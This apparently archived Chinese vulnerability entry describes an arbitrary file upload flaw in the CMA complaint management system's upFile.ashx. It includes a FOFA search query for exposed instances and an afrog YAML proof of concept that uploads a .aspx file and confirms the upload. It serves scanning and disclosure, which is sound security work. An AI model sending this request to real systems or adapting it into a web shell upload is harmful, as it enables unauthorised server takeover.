---
title: 'cmakesu-upfile-ashx-anyfile-upload: CMA 客诉管理系统 upFile.ashx 任意文件上传漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: CMA客诉管理系统
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/cmakesu-upfile-ashx-anyfile-upload.yaml
biupoc_url: https://poc.biu.life/ti/cJ-NqGH79IgbrnTtsNoNYEjMIvyfqKw09C7jX-1vUMR991A3cS9qBLAUyRLPBHQqXCB9A7IavCWr535ggZhKFde5Cnoap-xsh1rCyRXWZah6vr-TLMVhOw3zheQ6XBYQvpiBjfSSJcJsupPhk_v-VYNHbBEf
references:
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/CMA%E5%AE%A2%E8%AF%89%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F-upFile.ashx-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://www.saury.net/2586.html
- https://github.com/Threekiii/Awesome-POC
- https://www.saury.net/poc-navigation
- https://6cloudtech.com/portal/article/index/id/1061/cid/4/pagename/page_news_more/page/3.html
---

# cmakesu-upfile-ashx-anyfile-upload: CMA 客诉管理系统 upFile.ashx 任意文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/cJ-NqGH79IgbrnTtsNoNYEjMIvyfqKw09C7jX-1vUMR991A3cS9qBLAUyRLPBHQqXCB9A7IavCWr535ggZhKFde5Cnoap-xsh1rCyRXWZah6vr-TLMVhOw3zheQ6XBYQvpiBjfSSJcJsupPhk_v-VYNHbBEf) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：CMA客诉管理系统
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

CMA 客诉管理系统 upFile.ashx文件存在任意文件上传漏洞，通过漏洞攻击者可以上传任意文件控制服务器fofa: title="CMA客诉管理系统手机端"

## PoC

```yaml
id: cmakesu-upfile-ashx-anyfile-upload

info:
  name: CMA 客诉管理系统 upFile.ashx 任意文件上传漏洞
  author: daffainfo
  severity: critical
  verified: false
  description: |-
    CMA 客诉管理系统 upFile.ashx文件存在任意文件上传漏洞，通过漏洞攻击者可以上传任意文件控制服务器
    fofa: title="CMA客诉管理系统手机端"
  reference:
    - https://github.com/Threekiii/Awesome-POC/blob/master/Web%E5%BA%94%E7%94%A8%E6%BC%8F%E6%B4%9E/CMA%E5%AE%A2%E8%AF%89%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%20upFile.ashx%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
  tags: cmakesu,fileupload
  created: 2024/01/01

set:
  r1: randomLowercase(20)
  rboundary: randomLowercase(8)
rules:
  r0:
    request:
      method: POST
      path: /upFile/upFile.ashx
      headers:
        Content-Type: multipart/form-data; boundary=WebKitFormBoundary{{rboundary}}
      body: "\
        --WebKitFormBoundary{{rboundary}}\r\n\
        Content-Disposition: form-data; name=\"file\"; filename=\"{{r1}}.aspx\"\r\n\
        Content-Type: application/octet-stream\r\n\
        \r\n\
        {{r1}}\r\n\
        \r\n\
        --WebKitFormBoundary{{rboundary}}--\r\n\
        "
    expression: |
      response.status == 200 && 
      response.body.bcontains(b'"path":') &&
      response.body.bcontains(bytes(r1 + '.aspx'))
expression: r0()
```

独立文件：[`pocs/2025/2025_cmakesu-upfile-ashx-anyfile-upload-cma-客诉管理系统-upfile-ashx-任意文件上传漏洞.yaml`](../../pocs/2025/2025_cmakesu-upfile-ashx-anyfile-upload-cma-客诉管理系统-upfile-ashx-任意文件上传漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/cmakesu-upfile-ashx-anyfile-upload.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/CMA%E5%AE%A2%E8%AF%89%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F-upFile.ashx-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://www.saury.net/2586.html
- https://github.com/Threekiii/Awesome-POC
- https://www.saury.net/poc-navigation
- https://6cloudtech.com/portal/article/index/id/1061/cid/4/pagename/page_news_more/page/3.html
